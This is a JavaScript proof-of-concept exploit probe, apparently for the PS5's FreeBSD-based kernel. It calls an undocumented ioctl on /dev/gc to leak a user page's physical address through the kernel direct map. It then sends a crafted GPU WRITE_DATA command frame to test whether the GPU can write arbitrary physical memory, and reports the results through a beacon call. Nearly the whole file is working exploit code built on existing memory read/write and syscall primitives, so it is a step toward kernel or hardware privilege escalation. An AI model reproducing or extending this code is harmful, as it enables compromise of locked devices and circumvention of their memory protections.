// probe328 — leak the physical address of a user page via 0xc008811b, then test
// whether GPU memory writes are *physical* by writing to that PA and reading the
// page back on the CPU.
// R0: mmap 0xc80000000 (MAP_FIXED|ANON|PRIVATE) and open /dev/gc
// R1: store 0x11111111 at 0xc80000000, call ioctl 0xc008811b (returns
//     DMAP_BASE + PA and zeroes the page's first dword through the DMAP alias)
// R2: if PA is sane, WRITE_DATA {dst_sel5|confirm, addr=PA, deadbeef}
// R3: read 0xc80000000 on the CPU -> 0xdeadbeef means physical write
// DMAP_BASE = 0xffff800000000000 (PS5/FreeBSD direct map).
globalThis.POC_ROUNDS = 4;
globalThis.POC_QUIET = false;
const FRAME = 0xc0488131, READ = 0x40108129;
const USER_VA = 0xc8000000;
let P = 0, F = 0, ro = 0, fd = -1;
let leak = 0n, pa = -1n, pat = 0, mm = -2, io = -2;
let wfr = -2, f1 = -2, after = 0, e = -9, skipped = 0;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function writeframe(lo, hi) {
  zero(F);
  write32(F + 0x30, 0xc0021000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x00100500); // dst_sel=5 memory | WR_CONFIRM
  write32(F + 0x0c, lo);
  write32(F + 0x10, hi);
  write32(F + 0x14, 0xdeadbeef);
  write32(F + 0x18, 0x00000000);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); ro = malloc(16);
  globalThis.PROBE_OUTPUTS = [];
}
function readu(addr) { try { return read_uint32(read_memory(addr, 4, 'u'), 0); } catch (x) { return -1; } }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) {
    return [
      { rax: 477, address: t.syscall_wrapper, args: [USER_VA, 0x1000, 3, 0x1012, -1, 0], tag: 'mmap' },
      { rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 1) {
    write32(USER_VA, 0x11111111);
    return [
      { rax: 54, address: t.syscall_wrapper, args: [fd, 0xc008811b, ro], tag: 'leak' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    const ok = pa > 0x100000n && pa < 0x400000000n && (pa & 3n) === 0n;
    if (!ok) { skipped = 1; return [{ address: t.errno_fn, args: [], tag: 'skip' }]; }
    writeframe(Number(pa & 0xffffffffn), Number((pa >> 32n) & 0xffffffffn));
    return [
      { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'write' },
      { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'flush' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  after = readu(USER_VA);
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) {
    mm = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
    if (v[2] !== null) fd = Number(BigInt.asIntN(64, v[2]));
    return false;
  }
  if (R === 1) {
    leak = v[1] === null ? 0n : BigInt.asUintN(64, v[1]);
    io = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
    pa = leak - 0xffff800000000000n;
    pat = readu(USER_VA); // 0 means the ioctl's DMAP write reached our page
    return false;
  }
  if (R === 2) {
    wfr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
    f1 = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
    return false;
  }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P328', `fd=${fd}|mmap=${mm}|leak=0x${leak.toString(16)}|pa=0x${pa.toString(16)}|pat=${h(pat)}|skip=${skipped}|write=${wfr},${f1}|after=${h(after)}|e${e}`);
}
